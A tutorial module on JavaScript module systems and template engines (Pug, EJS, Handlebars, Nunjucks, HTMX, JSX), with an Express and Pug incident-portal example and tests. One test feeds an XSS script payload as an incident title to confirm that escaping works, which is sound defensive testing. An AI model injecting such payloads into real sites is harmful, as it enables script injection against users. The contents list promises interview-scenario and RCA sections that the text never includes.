# 📦📄 Module 05: JS / `.mjs` / `.cjs` Module Systems & HTML Alternatives (Pug, EJS, Handlebars, Nunjucks, HTMX, JSX)

| [🧭 Roadmap](00_README_frontend_roadmap.md) | [⚛️ Module 01: React](01_react_ecosystem_state_routing_forms_testing.md) | [🅰️ Module 02: Angular](02_angular_ecosystem_signals_rxjs_ngrx_testing.md) | [🟢🐹 Module 04: Vue 3 & Ember](04_vuejs_and_emberjs_complete_guide_and_scenarios.md) |
| --- | --- | --- | --- |

A complete, production-grade guide to **JavaScript Module Systems (`.js` vs. `.mjs` vs. `.cjs`)**—CommonJS (`require`/`module.exports`), ES Modules (`import`/`export`, live bindings, top-level `await`, tree-shaking, `package.json` `"exports"`), and Node.js loader internals—paired with **HTML Alternatives & Server/Client Template Engines**: **Pug (Jade)**, **EJS**, **Handlebars**, **Nunjucks**, **HTMX (HTML-over-the-wire)**, and **JSX/TSX**. Includes **plain-English mental models**, **Java/Thymeleaf/JSP analogies**, **Without-Library vs. With-Library comparisons**, **engine internals**, a **full ESM `.mjs` + Express + Pug + HTMX Incident Triage Portal**, and **35+ Basic-to-Advanced Interview Scenarios**.

---

## 📑 Table of Contents

1. [Detailed Plain-English Explanation (Start Here!)](#1-detailed-plain-english-explanation-start-here)
2. [For Java Developers (JPMS, Maven, Thymeleaf & JSP Analogies)](#2-for-java-developers-jpms-maven-thymeleaf--jsp-analogies)
3. [Without-Library vs. With-Library](#3-without-library-vs-with-library)
4. [JavaScript Module Systems Deep Dive (`.js` vs. `.mjs` vs. `.cjs`)](#4-javascript-module-systems-deep-dive-js-vs-mjs-vs-cjs)
   - [4.1 CommonJS (`.cjs` / Legacy `.js`) & Node.js `Module._compile` Internals](#41-commonjs-cjs--legacy-js--nodejs-module_compile-internals)
   - [4.2 ES Modules (`.mjs` / `"type": "module"`) & 3-Phase Loader Internals](#42-es-modules-mjs--type-module--3-phase-loader-internals)
   - [4.3 Live Bindings, Top-Level `await`, Tree-Shaking & `__dirname` Replacement](#43-live-bindings-top-level-await-tree-shaking--__dirname-replacement)
   - [4.4 `package.json` `"exports"`, Dual CJS/ESM Publishing & Interop (`createRequire`)](#44-packagejson-exports-dual-cjsesm-publishing--interop-createrequire)
5. [HTML Alternatives & Template Engines Deep Dive](#5-html-alternatives--template-engines-deep-dive)
   - [5.1 Pug (Jade): Indentation Syntax, Mixins, Inheritance & `!{}` XSS Trap](#51-pug-jade-indentation-syntax-mixins-inheritance--xss-trap)
   - [5.2 EJS (Embedded JavaScript): `<%`, `<%=`, `<%-` & Includes](#52-ejs-embedded-javascript----includes)
   - [5.3 Handlebars: Logic-Less `{{}}`, `{{{}}}`, Helpers & Partials](#53-handlebars-logic-less---helpers--partials)
   - [5.4 Nunjucks: Jinja2 Inheritance, Macros, Filters & Async](#54-nunjucks-jinja2-inheritance-macros-filters--async)
   - [5.5 HTMX: HTML-Over-The-Wire (HATEOAS) vs. SPA](#55-htmx-html-over-the-wire-hateoas-vs-spa)
   - [5.6 JSX / TSX: Compile-Time Transform, Escaping & Server-Side JSX](#56-jsx--tsx-compile-time-transform-escaping--server-side-jsx)
6. [Real-Time Project: ESM `.mjs` + Express + Pug + HTMX Incident Triage Portal](#6-real-time-project-esm-mjs--express--pug--htmx-incident-triage-portal)
7. [36 Basic-to-Advanced Interview Scenarios (Modules, Templates & HTMX)](#7-36-basic-to-advanced-interview-scenarios-modules-templates--htmx)
8. [War Room RCAs & Quick-Reference Decision Matrix](#8-war-room-rcas--quick-reference-decision-matrix)

---

## 1. Detailed Plain-English Explanation (Start Here!)

### Part 1: Why Do `.js`, `.mjs`, and `.cjs` All Exist?
In the early days of JavaScript (1995–2009), JavaScript had **no `import` or `export` keywords at all**. In the browser, you loaded `<script src="a.js">` and `<script src="b.js">`, and every file dumped variables into the same global `window` object—causing constant naming collisions.

When **Node.js** arrived in 2009 to run JavaScript on servers, it invented its own module system called **CommonJS (CJS)** using `require('./math')` and `module.exports = ...`. Years later, in 2015 (ES6), the official JavaScript language specification standardized **ES Modules (ESM)** using `import` and `export`.

Now Node.js had to support **both** systems without breaking millions of existing npm packages:
- **`.cjs` (CommonJS):** Explicitly tells Node.js: *"Always treat this file as CommonJS (`require` / `module.exports`), even if the project defaults to ESM."*
- **`.mjs` (Module JS / ESM):** Explicitly tells Node.js: *"Always treat this file as an ES Module (`import` / `export`), even if the project defaults to CommonJS."*
- **`.js` (Ambiguous / Context-Dependent):** Node.js checks the nearest `package.json`:
  - If `"type": "module"` is set -> `.js` is treated as **ESM**.
  - If `"type": "commonjs"` (or `"type"` is omitted) -> `.js` is treated as **CommonJS**.

### Part 2: Why Do HTML Alternatives & Template Engines Exist?
Raw HTML is **static**—it has no `for` loops, no `if` statements, no reusable `<Navbar>` layout inheritance, and no way to insert database data (`Hello, {{ userName }}`) by itself.

Engineers solved this in three ways:
1. **Server-Side Template Engines (`Pug`, `EJS`, `Handlebars`, `Nunjucks`):**
   Your Node.js server takes a template file + database JSON, renders complete HTML on the server, and sends ready-to-display HTML to the browser.
   - **Pug** removes `<` `>` closing tags completely, using Python-style indentation.
   - **EJS** lets you write plain JavaScript inside `<% ... %>` tags directly inside HTML.
   - **Handlebars** restricts logic (`{{if}}`, `{{each}}`) so templates stay clean and presentation-only.
   - **Nunjucks** brings Python Jinja2's powerful `{% block %}` inheritance and `| filter` pipelines to JS.
2. **HTML-Over-The-Wire (`HTMX`):**
   Instead of building a heavy React/Angular SPA that downloads 500 KB of JS and fetches JSON APIs, **HTMX** lets *any* HTML element (`<button hx-post="/triage" hx-target="#row-42" hx-swap="outerHTML">`) ask the server for a small HTML fragment and swap just that piece of the page in-place!
3. **Compile-Time UI Trees (`JSX / TSX`):**
   Instead of string-based templates, **JSX** lets you write HTML-like syntax directly inside JavaScript/TypeScript functions (`return <Card title={name} />`), compiled into fast function calls (`jsx(Card, { title: name })`).

---

## 2. For Java Developers (JPMS, Maven, Thymeleaf & JSP Analogies)

| JS / HTML Concept | Java / Spring Boot Equivalent | Key Mental Model & Difference |
| --- | --- | --- |
| **CommonJS (`.cjs` / `require()`)** | Dynamic `Class.forName()` / `ServiceLoader` at runtime | Synchronous, dynamic (`require()` can sit inside an `if`), caches exported object reference. |
| **ES Modules (`.mjs` / `import`)** | Java `import` + JPMS `module-info.java` `exports` | Static, declarative at file top; enables compile-time dead-code elimination (tree-shaking). |
| **`package.json` `"exports"`** | JPMS `exports com.acme.api;` (encapsulating internal packages) | Prevents consumers from importing private internal files like `pkg/dist/internal/helper.js`. |
| **EJS (`<% ... %>`)** | **JSP (JavaServer Pages)** `<% ... %>` / `<%= ... %>` | Embeds raw host-language code directly inside HTML. Powerful, easy to abuse with business logic. |
| **Pug / Nunjucks** | **Thymeleaf** (`th:replace`, `layout:decorate`) | Supports layout inheritance (`extends` / `block`), fragments/mixins, and auto-escaping. |
| **Handlebars** | **Mustache / JMustache** | Logic-less `{{ }}` placeholders; forces formatting logic into registered Java/JS helpers. |
| **HTMX** | **Thymeleaf Fragments + `htmx` / Spring `HtmxResponse`** | Server controller returns *only* a HTML fragment (`return "fragments/incident-row :: row"`) instead of JSON or a full page! |
| **JSX / TSX** | **JTE (Java Template Engine) / Rocker** | Compiled to strongly-typed functions at build time; type errors fail the build, not at runtime. |

---

## 3. Without-Library vs. With-Library

Let's compare rendering a **list of active incidents** with XSS protection and interactive status updates **Without Libraries** vs. **With Pug + HTMX**.

### 3.1 Without Libraries (Manual String Concatenation + XSS Trap)
```js
// server-naive.js (CommonJS, no template engine, no HTMX)
function escapeHtml(str) {
  return String(str)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

function renderIncidentsPage(incidents) {
  // Problem 1: Forget escapeHtml() ONCE and you have a Stored XSS vulnerability!
  // Problem 2: No layout inheritance—header/nav/footer must be duplicated across every route.
  const rows = incidents
    .map(
      (inc) => `
      <tr id="inc-${escapeHtml(inc.id)}">
        <td>${escapeHtml(inc.title)}</td>
        <td>${escapeHtml(inc.severity)}</td>
        <td>
          <button onclick="resolveIncident('${escapeHtml(inc.id)}')">Resolve</button>
        </td>
      </tr>`
    )
    .join('');

  return `<!DOCTYPE html>
  <html>
    <body>
      <table><tbody>${rows}</tbody></table>
      <script>
        async function resolveIncident(id) {
          // Problem 3: Hand-rolled fetch + manual DOM replacement
          const res = await fetch('/incidents/' + id + '/resolve', { method: 'POST' });
          const data = await res.json();
          document.getElementById('inc-' + id).cells[1].textContent = data.status;
        }
      </script>
    </body>
  </html>`;
}
```

### 3.2 With Pug + HTMX (Zero Hand-Rolled `fetch`, Auto-Escaped, Layout-Inherited)
```pug
//- views/partials/incident-row.pug
tr(id=`inc-${inc.id}`)
  td= inc.title
  td= inc.severity
  td
    button(
      type="button"
      hx-post=`/incidents/${inc.id}/resolve`
      hx-target=`#inc-${inc.id}`
      hx-swap="outerHTML"
    ) Resolve
```
**What Pug + HTMX solved:**
1. `td= inc.title` **automatically HTML-escapes** `inc.title` (zero manual `escapeHtml()`).
2. `extends ../layouts/base.pug` gives clean layout inheritance.
3. Zero custom client-side JavaScript `fetch()` or `document.getElementById()`—HTMX intercepts the button click, sends `POST /incidents/42/resolve`, receives the updated `<tr>` HTML fragment, and swaps `#inc-42` cleanly.

---

## 4. JavaScript Module Systems Deep Dive (`.js` vs. `.mjs` vs. `.cjs`)

### 4.1 CommonJS (`.cjs` / Legacy `.js`) & Node.js `Module._compile` Internals

CommonJS was designed for **synchronous filesystem loading** on a server.

#### How `require()` Works Internally
When Node.js executes `const math = require('./math.cjs')`, it runs a 5-step pipeline inside `Module._load`:
1. **Resolution:** Resolves `'./math.cjs'` to an absolute path (checking `.js`, `.json`, `.node`, or `node_modules/`).
2. **Cache Check (`Module._cache`):** If `require.cache[resolvedPath]` exists, it **immediately returns `cachedModule.exports`** without re-executing the file! Modules are singletons by default.
3. **IIFE Wrapping (`Module.wrap`):** Node wraps your file's source code in a function before compiling it in V8:
   ```js
   (function (exports, require, module, __filename, __dirname) {
     // Your CJS module code runs here!
   });
   ```
   That is why `__dirname`, `__filename`, `require`, `module`, and `exports` feel like globals in CJS, even though they are actually **function parameters**!
4. **Execution & Return:** Node executes the wrapped function and returns `module.exports`.

#### The `exports` vs. `module.exports` Trap
Initially, `exports` is just a local parameter pointing to `module.exports` (`const exports = module.exports = {}`):
- `exports.add = (a, b) => a + b;` -> **Works** (mutates the shared object).
- `exports = (a, b) => a + b;` -> **BROKEN!** Reassigning `exports` breaks the reference to `module.exports`; callers receive `{}`!
- `module.exports = (a, b) => a + b;` -> **Works** (replaces the actual exported value).

#### CJS Circular Dependency Partial-Object Trap
Because CJS executes synchronously *as it encounters `require()`*, if `a.cjs` requires `b.cjs` and `b.cjs` requires `a.cjs`, `b.cjs` receives whatever `a.cjs` had attached to `module.exports` *before* `require('./b.cjs')` was called—an **incomplete/partial object**!

---

### 4.2 ES Modules (`.mjs` / `"type": "module"`) & 3-Phase Loader Internals

ES Modules (ESM) were designed for **both browsers (async network) and servers (Node.js)**, with static analyzability at the core.

#### The 3-Phase ESM Loader Pipeline
Unlike CJS (which parses and executes one file at a time synchronously), the ESM loader separates loading into **three distinct phases**:

```
Phase 1: CONSTRUCTION (Parse)
  - Read entry file (.mjs) -> parse AST -> find all static `import` specifiers
  - Recursively fetch/read every imported file into the Module Map (no code runs yet!)

Phase 2: INSTANTIATION (Link Live Bindings)
  - Allocate memory slots ("boxes") for every `export`
  - Link every `import` to the exact same memory slot as its corresponding `export`
  - Still NO top-level code has executed!

Phase 3: EVALUATION (Execute)
  - Execute top-level module code in depth-first post-order (dependencies first)
  - Fill the pre-allocated export memory slots with actual values
```

**Why this 3-phase design is huge:**
1. Static `import` / `export` must be at the top level (never inside `if (...)`).
2. Because all bindings are linked in **Phase 2** before **Phase 3** runs, ESM handles circular dependencies much more cleanly (via live bindings, though accessing an uninitialized `let`/`const` before evaluation still hits the Temporal Dead Zone).

---

### 4.3 Live Bindings, Top-Level `await`, Tree-Shaking & `__dirname` Replacement

| Feature | CommonJS (`.cjs`) | ES Modules (`.mjs`) |
| --- | --- | --- |
| **Export Semantics** | **Value Copy** at `require()` time. Later reassignment in exporter (`counter++`) is NOT seen by importer. | **Live Read-Only Binding.** Importer reads the live memory box—if exporter increments `counter++`, importer sees the new value! |
| **Loading** | Synchronous (`require()`) | Asynchronous static graph + dynamic `await import('./x.mjs')` |
| **Top-Level `await`** | **Not supported** (`SyntaxError`) | **Supported!** (`const db = await connectDb();`) — pauses dependent modules until resolved. |
| **Tree-Shaking** | Very hard (dynamic `require(var)` and `module.exports` mutations defeat static analysis) | **First-class** (Vite/Rollup/Webpack/esbuild statically eliminate unused `export`s). |
| **`__dirname` / `__filename`** | Built-in function parameters | **Do not exist!** Use `import.meta.dirname` (Node 20.11+) or `fileURLToPath(import.meta.url)`. |
| **JSON Imports** | `const cfg = require('./config.json')` | `import cfg from './config.json' with { type: 'json' };` (Import Attributes). |

#### Replacing `__dirname` & `__filename` in `.mjs`
```js
// Compatible with Node 18+, 20+, 22+
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';

const __filename = fileURLToPath(import.meta.url);
const __dirname = dirname(__filename);

// Node 20.11+ shortcut:
// import.meta.dirname and import.meta.filename exist natively!
const viewsDir = join(__dirname, 'views');
```

---

### 4.4 `package.json` `"exports"`, Dual CJS/ESM Publishing & Interop (`createRequire`)

#### Conditional `"exports"` in `package.json`
Modern npm libraries ship **both** ESM and CJS builds and use `"exports"` to route consumers automatically while encapsulating internal files:

```json
{
  "name": "@acme/telemetry-sdk",
  "version": "2.1.0",
  "type": "module",
  "exports": {
    ".": {
      "import": {
        "types": "./dist/esm/index.d.mts",
        "default": "./dist/esm/index.mjs"
      },
      "require": {
        "types": "./dist/cjs/index.d.cts",
        "default": "./dist/cjs/index.cjs"
      }
    },
    "./package.json": "./package.json"
  }
}
```
- Note the `"types"` condition **must come before `"default"`** so TypeScript resolves `.d.mts` for ESM and `.d.cts` for CJS (`moduleResolution: "nodenext"`).
- Any deep import like `import '@acme/telemetry-sdk/dist/internal'` is **blocked** (`ERR_PACKAGE_PATH_NOT_EXPORTED`) because it's not listed in `"exports"`.

#### The Dual-Package Hazard
If an app loads `@acme/telemetry-sdk` via `import` (loading `dist/esm/index.mjs`) AND a dependency loads it via `require` (loading `dist/cjs/index.cjs`), **two separate copies** of the library exist in memory—breaking `instanceof` checks and singleton state!
- **Prevention:** Keep stateful singletons in a tiny CJS-only internal core wrapped by a thin ESM facade, or use `globalThis[Symbol.for('acme.sdk.state')]`.

#### CJS <-> ESM Interop Rules in Node.js
1. **ESM importing CJS:** Always works! `import pkg from 'cjs-lib';` (Node synthesizes a `default` export from `module.exports`, plus named exports if `cjs-module-lexer` can detect them statically).
2. **CJS requiring ESM:**
   - In Node 18/20: `require('./esm.mjs')` throws `ERR_REQUIRE_ESM`—use async `await import('./esm.mjs')` instead.
   - In Node 20.19+ / 22+: `require(esm)` works *only* if the ESM module does **not** use top-level `await`.
3. **Using `require` inside `.mjs` (e.g., to load JSON or native `.node` addons):**
   ```js
   import { createRequire } from 'node:module';
   const require = createRequire(import.meta.url);
   const legacyConfig = require('./legacy-config.json');
   ```

---

## 5. HTML Alternatives & Template Engines Deep Dive

### 5.1 Pug (Jade): Indentation Syntax, Mixins, Inheritance & `!{}` XSS Trap

**Pug** (formerly named Jade until trademark rename in 2016) is a whitespace-sensitive HTML template engine for Node.js. Instead of writing `<div class="card"><span>Hello</span></div>`, you write indentation-based tags.

#### Core Syntax & Features
```pug
//- views/layouts/base.pug
doctype html
html(lang="en")
  head
    meta(charset="utf-8")
    title= pageTitle
    block headScripts
  body
    header.topbar
      a.brand(href="/") Incident Ops
    main.container
      block content
    footer.muted Powered by Express + Pug
```

```pug
//- views/incidents/index.pug
extends ../layouts/base.pug

//- Reusable Mixin (like a function returning HTML)
mixin severityBadge(level)
  - const cls = level === 'SEV-1' ? 'badge--critical' : 'badge--normal'
  span.badge(class=cls)= level

block content
  h1 Active Incidents (#{incidents.length})
  if incidents.length === 0
    p.empty No active incidents.
  else
    ul.incident-list
      each inc in incidents
        li.incident-row(id=`inc-${inc.id}`)
          +severityBadge(inc.severity)
          strong= inc.title
```

#### Buffered `=` vs. Unbuffered `-` vs. Unescaped `!{}` (XSS Trap!)
- **`- const x = 10`** (Unbuffered code): Executes JS logic without outputting HTML.
- **`p= userBio`** or **`#{userBio}`** (Buffered **escaped**): Automatically converts `<script>` into `&lt;script&gt;`. **Safe by default!**
- **`p!= rawHtml`** or **`!{rawHtml}`** (Buffered **unescaped**): Injects raw HTML directly into the DOM! **DANGER:** Never pass user-controlled input to `!=` or `!{}` without sanitizing via `sanitize-html` or `DOMPurify` first.

#### Pug Internals: How Pug Compiles Templates
Pug is not a regex string-replacer—it is a full compiler pipeline:
```
Pug Source (.pug) -> pug-lexer (Tokens) -> pug-parser (AST) -> pug-linker (resolves extends/block/include) -> pug-code-gen (JS Function string) -> Cached `fn(locals)`
```
In production (`NODE_ENV=production`), Express caches the compiled JS function `fn(locals)` in memory, making subsequent renders pure string concatenation at tens of thousands of pages per second!

---

### 5.2 EJS (Embedded JavaScript): `<%`, `<%=`, `<%-` & Includes

**EJS** keeps standard HTML tags and embeds JavaScript inside delimiter tags—making it the closest Node.js equivalent to **Java JSP** or **Ruby ERB**.

| Tag | Meaning | Escaping | Example |
| --- | --- | --- | --- |
| `<% ... %>` | Scriptlet (control flow: `if`, `for`) | None (no output) | `<% incidents.forEach(inc => { %> ... <% }) %>` |
| `<%= ... %>` | Output expression | **HTML-escaped** (Safe) | `<h2><%= inc.title %></h2>` |
| `<%- ... %>` | Output **raw unescaped** HTML | **UNESCAPED (XSS risk!)** | `<%- include('partials/header') %>` |
| `<%# ... %>` | Comment (stripped from output) | None | `<%# Internal note %>` |

```html
<!-- views/incidents.ejs -->
<%- include('partials/head', { title: 'Incidents' }) %>
<main>
  <h1>Incidents (<%= incidents.length %>)</h1>
  <% if (incidents.length === 0) { %>
    <p>All clear!</p>
  <% } else { %>
    <ul>
      <% for (const inc of incidents) { %>
        <li><%= inc.severity %>: <%= inc.title %></li>
      <% } %>
    </ul>
  <% } %>
</main>
```
**Tradeoff vs. Pug:** EJS has zero new syntax to learn (just HTML + JS), but lacks built-in `extends`/`block` layout inheritance (you rely on `include()` top/bottom partials or `express-ejs-layouts`).

---

### 5.3 Handlebars: Logic-Less `{{}}`, `{{{}}}`, Helpers & Partials

**Handlebars** (superset of Mustache) enforces **"logic-less" templates**: you cannot write arbitrary JS expressions like `{{ a + b * 2 }}` or `{{ items.filter(...) }}` inside the template. Formatting and conditions live in registered **Helpers**.

```handlebars
{{!-- views/incidents.hbs --}}
<h1>Active Incidents</h1>
{{#if incidents.length}}
  <ul>
    {{#each incidents as |inc|}}
      <li>
        {{> severityBadge level=inc.severity}}
        <span>{{uppercase inc.title}}</span>
        {{!-- Triple-stash {{{ }}} is UNESCAPED! Avoid for user input --}}
      </li>
    {{/each}}
  </ul>
{{else}}
  <p>No active incidents.</p>
{{/if}}
```
```js
import Handlebars from 'handlebars';
Handlebars.registerHelper('uppercase', (str) => String(str).toUpperCase());
```
**Key Strength:** Templates can be **precompiled** (`handlebars -p`) into tiny JS functions for client or server use, and non-programmer designers can read them easily without raw JS clutter.

---

### 5.4 Nunjucks: Jinja2 Inheritance, Macros, Filters & Async

Built by Mozilla and inspired by Python's **Jinja2**, **Nunjucks** combines standard HTML syntax with Pug-level inheritance (`{% extends %}`, `{% block %}`), **Macros** (like Pug mixins), and **Pipe Filters** (`{{ title | trim | upper }}`).

```njk
{# views/incidents.njk #}
{% extends "layouts/base.njk" %}

{% macro badge(level) %}
  <span class="badge badge--{{ level | lower }}">{{ level }}</span>
{% endmacro %}

{% block content %}
  <h1>Incidents ({{ incidents | length }})</h1>
  {% for inc in incidents %}
    <div>
      {{ badge(inc.severity) }}
      {{ inc.title }}
      {# Use | safe ONLY for trusted, pre-sanitized HTML #}
    </div>
  {% else %}
    <p>No active incidents.</p>
  {% endfor %}
{% endblock %}
```
**Bonus Feature:** Nunjucks supports **asynchronous filters and extensions** (`env.addFilter('fetchUser', asyncFn, true)`), whereas Pug, EJS, and Handlebars expect synchronous data preparation before rendering.

---

### 5.5 HTMX: HTML-Over-The-Wire (HATEOAS) vs. SPA

**HTMX** (~14 KB gzipped, zero dependencies) extends HTML itself so *any* element can issue `GET`, `POST`, `PUT`, `PATCH`, or `DELETE` HTTP requests and swap the returned **HTML fragment** into the DOM—reviving **HATEOAS (Hypermedia As The Engine Of Application State)**.

#### Core HTMX Attributes
| Attribute | Purpose | Example |
| --- | --- | --- |
| **`hx-get` / `hx-post` / `hx-patch` / `hx-delete`** | HTTP method + endpoint | `hx-post="/incidents/42/resolve"` |
| **`hx-trigger`** | Event + modifiers (`delay`, `changed`, `every 5s`) | `hx-trigger="input changed delay:300ms, search"` |
| **`hx-target`** | CSS selector (or `this`, `closest tr`, `next div`) for where response HTML goes | `hx-target="#incident-table-body"` |
| **`hx-swap`** | How to insert HTML (`innerHTML`, `outerHTML`, `beforeend`, `afterbegin`, `delete`) | `hx-swap="outerHTML"` |
| **`hx-boost="true"`** | Progressively enhances normal `<a>` links & `<form>`s into AJAX swaps | `<body hx-boost="true">` |
| **`hx-swap-oob="true"`** | **Out-of-Band Swap:** Update a *second* element (e.g., header badge count) from the same response! | `<span id="open-count" hx-swap-oob="true">3</span>` |

#### HTMX Internals: How It Works Under the Hood
1. On DOM load (`htmx.process(document.body)`), HTMX scans for `hx-*` attributes and attaches event listeners.
2. When triggered, HTMX issues an **`XMLHttpRequest`** (not `fetch`, so it supports upload progress events!) with special request headers:
   - `HX-Request: true` (lets your Express/Spring controller know to return a *partial fragment* instead of a full `<html>` page!)
   - `HX-Current-URL`, `HX-Trigger`, `HX-Target`
3. When the server responds with HTML (HTTP 200), HTMX parses it, **extracts any `[hx-swap-oob]` elements** to update elsewhere on the page, and swaps the main payload into `hx-target` (even supporting CSS View Transitions via `swap:100ms` or `transition:true`).
4. Server can also send **`HX-Trigger: incidentResolved`** response headers to trigger client-side events or **`HX-Redirect: /login`** on auth expiry!

---

### 5.6 JSX / TSX: Compile-Time Transform, Escaping & Server-Side JSX

**JSX** is not a runtime template engine—it is a **syntax extension to JavaScript/TypeScript** transformed at build time (by TypeScript `tsc`, Babel, esbuild, or SWC) into plain function calls:

```tsx
// Written in .tsx:
<IncidentRow id={inc.id} severity="SEV-1">
  <span>{inc.title}</span>
</IncidentRow>

// Compiled output (React Automatic Runtime `jsx: "react-jsx"`):
import { jsx as _jsx } from 'react/jsx-runtime';
_jsx(IncidentRow, {
  id: inc.id,
  severity: 'SEV-1',
  children: _jsx('span', { children: inc.title }),
});
```
- **Auto-escaping:** `{inc.title}` is passed as a string child and escaped by React/Preact/Hono before DOM/HTML insertion. Only `dangerouslySetInnerHTML={{ __html: ... }}` bypasses escaping.
- **Server-Side JSX without React:** Lightweight frameworks like **Hono** (`hono/jsx`) use JSX purely as a **type-safe server-side HTML template engine** on Node.js/Cloudflare Workers—giving you TypeScript compile-time prop checking for server-rendered HTML + HTMX!

---

## 6. Real-Time Project: ESM `.mjs` + Express + Pug + HTMX Incident Triage Portal

Let's build a complete, runnable-architecture **Incident Triage Portal** using:
- **Node.js Native ESM (`"type": "module"` + `.mjs` files)**
- **Express 5**
- **Pug** (layout inheritance + mixins + partial fragments)
- **HTMX** (debounced live search, inline status transitions, and `hx-swap-oob` live counter badge)

### 6.1 `package.json` (ESM Configuration)
```json
{
  "name": "incident-triage-portal",
  "version": "1.0.0",
  "type": "module",
  "private": true,
  "scripts": {
    "start": "node src/server.mjs",
    "dev": "node --watch src/server.mjs",
    "test": "node --test tests/*.test.mjs"
  },
  "dependencies": {
    "express": "^5.0.0",
    "helmet": "^8.0.0",
    "pug": "^3.0.3"
  }
}
```

### 6.2 ESM Express Server & Routes (`src/server.mjs` & `src/routes/incidents.mjs`)

```js
// src/server.mjs
import express from 'express';
import helmet from 'helmet';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { incidentsRouter } from './routes/incidents.mjs';

const __dirname = dirname(fileURLToPath(import.meta.url));
const app = express();

// Security headers (CSP allows HTMX script from self or unpkg if configured)
app.use(
  helmet({
    contentSecurityPolicy: {
      directives: {
        defaultSrc: ["'self'"],
        scriptSrc: ["'self'", 'https://unpkg.com'],
      },
    },
  })
);

app.use(express.urlencoded({ extended: false }));
app.use(express.json());

// Configure Pug view engine
app.set('views', join(__dirname, 'views'));
app.set('view engine', 'pug');

app.use('/incidents', incidentsRouter);
app.get('/', (_req, res) => res.redirect('/incidents'));

const PORT = Number(process.env.PORT ?? 3000);
app.listen(PORT, () => {
  console.log(`Incident Triage Portal listening on http://localhost:${PORT}`);
});
```

```js
// src/routes/incidents.mjs
import { Router } from 'express';

export const incidentsRouter = Router();

// In-memory store (replace with PostgreSQL / Prisma in production)
const incidents = [
  { id: 'INC-101', title: 'Checkout Redis Timeout', severity: 'SEV-1', status: 'OPEN' },
  { id: 'INC-102', title: 'PDF Invoice Queue Lag', severity: 'SEV-2', status: 'OPEN' },
  { id: 'INC-103', title: 'Webhook Retry Spike', severity: 'SEV-3', status: 'RESOLVED' },
];

const openCount = () => incidents.filter((i) => i.status === 'OPEN').length;

// GET /incidents?q=...
incidentsRouter.get('/', (req, res) => {
  const q = String(req.query.q ?? '').trim().toLowerCase();
  const filtered = q
    ? incidents.filter(
        (i) => i.title.toLowerCase().includes(q) || i.id.toLowerCase().includes(q)
      )
    : incidents;

  // HTMX partial request -> return ONLY the table rows fragment!
  if (req.get('HX-Request') === 'true') {
    return res.render('partials/incident-rows', { incidents: filtered });
  }

  // Normal browser load / refresh -> return full Pug page
  return res.render('incidents/index', {
    pageTitle: 'Incident Triage Portal',
    incidents: filtered,
    openCount: openCount(),
    query: q,
  });
});

// POST /incidents/:id/resolve
incidentsRouter.post('/:id/resolve', (req, res) => {
  const target = incidents.find((i) => i.id === req.params.id);
  if (!target) {
    return res.status(404).send('Incident not found');
  }

  target.status = 'RESOLVED';

  // Return updated row + Out-Of-Band (OOB) updated open-count badge!
  return res.render('partials/incident-row-with-oob', {
    inc: target,
    openCount: openCount(),
  });
});
```

### 6.3 Pug Views (`layouts/base.pug`, `incidents/index.pug`, `partials/incident-row-with-oob.pug`)

```pug
//- src/views/layouts/base.pug
doctype html
html(lang="en")
  head
    meta(charset="utf-8")
    meta(name="viewport", content="width=device-width, initial-scale=1")
    title= pageTitle
    script(src="https://unpkg.com/htmx.org@2.0.4", defer)
  body(hx-boost="true")
    header.navbar
      strong Incident Ops Portal
      span#open-badge.badge Open: #{openCount}
    main
      block content
```

```pug
//- src/views/incidents/index.pug
extends ../layouts/base.pug

block content
  h1 Triage Queue
  input(
    type="search"
    name="q"
    value=query
    placeholder="Search incidents..."
    hx-get="/incidents"
    hx-trigger="input changed delay:250ms, search"
    hx-target="#incident-tbody"
    hx-push-url="true"
  )

  table
    thead
      tr
        th ID
        th Title
        th Severity
        th Status
        th Action
    tbody#incident-tbody
      include ../partials/incident-rows.pug
```

```pug
//- src/views/partials/incident-rows.pug
each inc in incidents
  include ./incident-row.pug
```

```pug
//- src/views/partials/incident-row.pug
tr(id=`row-${inc.id}`)
  td= inc.id
  td= inc.title
  td= inc.severity
  td= inc.status
  td
    if inc.status === 'OPEN'
      button(
        type="button"
        hx-post=`/incidents/${inc.id}/resolve`
        hx-target=`#row-${inc.id}`
        hx-swap="outerHTML"
      ) Resolve
    else
      span.muted Done
```

```pug
//- src/views/partials/incident-row-with-oob.pug
include ./incident-row.pug
span#open-badge.badge(hx-swap-oob="true") Open: #{openCount}
```
Notice how clean that architecture is: **zero client-side state store, zero JSON serialization/deserialization, zero webpack/vite build step**, and full progressive enhancement if `HX-Request` is absent!

### 6.4 CSRF Hardening for HTMX + Express ESM

When using cookie-based sessions with HTMX (`hx-post`, `hx-delete`), you must still protect against Cross-Site Request Forgery (CSRF). A clean pattern is embedding the CSRF token in `<meta name="csrf-token">` in `base.pug` and attaching it to every HTMX request via `htmx:configRequest`:

```pug
//- Inside base.pug <head>
meta(name="csrf-token", content=csrfToken)
script.
  document.addEventListener('htmx:configRequest', (evt) => {
    const token = document.querySelector('meta[name="csrf-token"]')?.getAttribute('content');
    if (token) evt.detail.headers['X-CSRF-Token'] = token;
  });
```

### 6.5 Automated Tests with Node.js Built-in Test Runner (`tests/incidents.test.mjs`)

Node 20/22 includes `node:test` and `node:assert/strict` out of the box—no Jest or Mocha required for `.mjs` projects!

```js
// tests/incidents.test.mjs
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import pug from 'pug';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

const __dirname = dirname(fileURLToPath(import.meta.url));
const rowTemplatePath = join(__dirname, '..', 'src', 'views', 'partials', 'incident-row.pug');

describe('Pug Incident Row Partial', () => {
  const renderRow = pug.compileFile(rowTemplatePath);

  it('auto-escapes malicious XSS payloads in incident title', () => {
    const html = renderRow({
      inc: {
        id: 'INC-999',
        title: '<script>alert("xss")</script>',
        severity: 'SEV-1',
        status: 'OPEN',
      },
    });

    assert.equal(html.includes('<script>'), false);
    assert.equal(html.includes('&lt;script&gt;'), true);
    assert.equal(html.includes('hx-post="/incidents/INC-999/resolve"'), true);
  });

  it('hides Resolve button when incident is already RESOLVED', () => {
    const html = renderRow({
      inc: { id: 'INC-103', title: 'Webhook Spike', severity: 'SEV-3', status: 'RESOLVED' },
    });

    assert.equal(html.includes('<button'), false);
    assert.equal(html.includes('Done'), true);
  });
});
```

